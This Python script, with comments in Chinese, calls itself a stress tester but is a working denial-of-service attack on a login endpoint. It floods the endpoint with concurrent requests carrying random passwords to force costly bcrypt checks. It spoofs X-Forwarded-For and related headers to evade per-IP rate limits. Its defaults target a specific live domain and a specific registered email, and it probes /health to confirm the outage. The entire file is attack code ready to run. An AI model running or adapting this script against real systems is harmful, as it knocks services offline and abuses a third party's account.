#!/usr/bin/env python3
"""
Sub2API 认证口 CPU 耗尽压测器 (bcrypt 放大)

原理:
  POST /api/v1/auth/login 对已存在的 email 会执行 bcrypt.CompareHashAndPassword
  (cost=10, 单次约 50~150ms CPU), 而限流 (auth-login 20/min/IP) 取的是可伪造的
  X-Forwarded-For, 每次请求换一个随机来源 IP 即可完全绕过限流。

用法:
  python dos_login.py --url https://api.xjzznb.xyz/api/v1/auth/login \
      --email 3694512240@qq.com --concurrency 128 --duration 60

  --probe 同时探测 /health, 观察服务是否被打到超时/高延迟。
"""
import argparse
import asyncio
import random
import statistics
import time
from collections import Counter

import httpx


def rand_ip() -> str:
    """随机公网形态的 IPv4, 用来伪造 X-Forwarded-For 绕过按 IP 限流。"""
    while True:
        a = random.randint(11, 223)
        if a in (10, 127, 169, 172, 192, 100, 17, 19):
            continue
        return f"{a}.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(1, 254)}"


def random_password() -> str:
    alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%"
    return "".join(random.choice(alphabet) for _ in range(16))


class Stats:
    def __init__(self):
        self.status = Counter()
        self.errors = Counter()
        self.lat = []
        self.start = 0.0
        self.end = 0.0
        self.sent = 0

    def pct(self, p):
        if not self.lat:
            return 0.0
        s = sorted(self.lat)
        k = min(len(s) - 1, int(len(s) * p / 100))
        return s[k]

    def report(self, title="结果"):
        dur = max(0.001, self.end - self.start)
        print(f"\n===== {title} =====")
        print(f"duration        : {dur:.1f}s")
        print(f"requests sent   : {self.sent}")
        print(f"throughput      : {self.sent / dur:.1f} req/s")
        if self.lat:
            print(f"latency ms      : p50={self.pct(50)*1000:.0f} p95={self.pct(95)*1000:.0f} max={max(self.lat)*1000:.0f} avg={statistics.mean(self.lat)*1000:.0f}")
        print(f"HTTP status     : {dict(self.status)}")
        print(f"transport errors: {dict(self.errors)}")


async def probe_health(client: httpx.AsyncClient, base: str, stop: asyncio.Event, out: list):
    """每秒探一次 /health, 记录延迟(ms)与状态码。"""
    health = base.rstrip("/") + "/health"
    while not stop.is_set():
        t0 = time.perf_counter()
        try:
            r = await client.get(health, timeout=httpx.Timeout(5.0, connect=3.0))
            dt = (time.perf_counter() - t0) * 1000
            out.append((dt, r.status_code))
        except Exception as e:
            out.append((-1.0, type(e).__name__))
        try:
            await asyncio.wait_for(stop.wait(), timeout=1.0)
        except asyncio.TimeoutError:
            pass


async def worker(client: httpx.AsyncClient, args, stats: Stats, stop: asyncio.Event):
    body_base = {"email": args.email}
    while time.time() < args.end_ts and not stop.is_set():
        body = dict(body_base)
        body["password"] = random_password()
        headers = {
            "Content-Type": "application/json",
            "X-Forwarded-For": rand_ip(),
            "X-Real-IP": rand_ip(),
            "CF-Connecting-IP": rand_ip(),
            "User-Agent": f"Mozilla/5.0 (X11; Linux x86_64) probe/{random.randint(1, 9999)}",
        }
        t0 = time.perf_counter()
        try:
            r = await client.post(args.url, json=body, headers=headers, timeout=args.timeout)
            dt = time.perf_counter() - t0
            stats.status[r.status_code] += 1
            stats.lat.append(dt)
            stats.sent += 1
        except Exception as e:
            stats.errors[type(e).__name__] += 1
            stats.sent += 1


async def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="https://api.xjzznb.xyz/api/v1/auth/login")
    ap.add_argument("--email", default="3694512240@qq.com", help="必须是站内已注册邮箱, 才会走到 bcrypt 校验")
    ap.add_argument("--concurrency", type=int, default=128)
    ap.add_argument("--duration", type=int, default=60)
    ap.add_argument("--timeout", type=float, default=30.0)
    ap.add_argument("--probe", action="store_true", help="同时探测 /health")
    args = ap.parse_args()

    base = "https://" + args.url.split("/")[2]
    args.end_ts = time.time() + args.duration
    stats = Stats()
    health_log = []
    stop = asyncio.Event()

    limits = httpx.Limits(max_connections=args.concurrency + 4, max_keepalive_connections=args.concurrency + 4)
    timeout = httpx.Timeout(connect=5.0, read=args.timeout, write=10.0, pool=30.0)
    async with httpx.AsyncClient(limits=limits, timeout=timeout, verify=True) as client:
        probe = asyncio.create_task(probe_health(client, base, stop, health_log)) if args.probe else None
        # 基线: 并发前先测 3 次健康
        if args.probe:
            for _ in range(3):
                t0 = time.perf_counter()
                try:
                    r = await client.get(base + "/health", timeout=httpx.Timeout(5.0, connect=3.0))
                    health_log.append(((time.perf_counter() - t0) * 1000, r.status_code))
                except Exception as e:
                    health_log.append((-1.0, type(e).__name__))
        stats.start = time.time()
        workers = [asyncio.create_task(worker(client, args, stats, stop)) for _ in range(args.concurrency)]
        # 运行中每 5 秒报一次进度
        while time.time() < args.end_ts:
            await asyncio.sleep(min(5.0, max(0.1, args.end_ts - time.time())))
            el = time.time() - stats.start
            print(f"[{el:5.1f}s] sent={stats.sent} rps={stats.sent/max(el,0.001):.0f} status={dict(stats.status)} err={dict(stats.errors)}", flush=True)
        await asyncio.gather(*workers, return_exceptions=True)
        stats.end = time.time()
        stop.set()
        if probe:
            await asyncio.gather(probe, return_exceptions=True)

        stats.report()

        if health_log:
            ok = [(d, s) for d, s in health_log if d >= 0]
            bad = [(d, s) for d, s in health_log if d < 0 or (isinstance(s, int) and s >= 500)]
            print("\n===== /health 探测 =====")
            if ok:
                ds = [d for d, _ in ok]
                print(f"样本={len(ok)} 状态={Counter(s for _, s in ok)}")
                print(f"延迟ms: min={min(ds):.0f} p50={statistics.median(ds):.0f} max={max(ds):.0f} avg={statistics.mean(ds):.0f}")
            print(f"失败/5xx样本数: {len(bad)} -> {bad[:10]}")
            seq = [round(d) if d >= 0 else s for d, s in health_log]
            print("逐次(ms/err):", seq)


if __name__ == "__main__":
    asyncio.run(main())
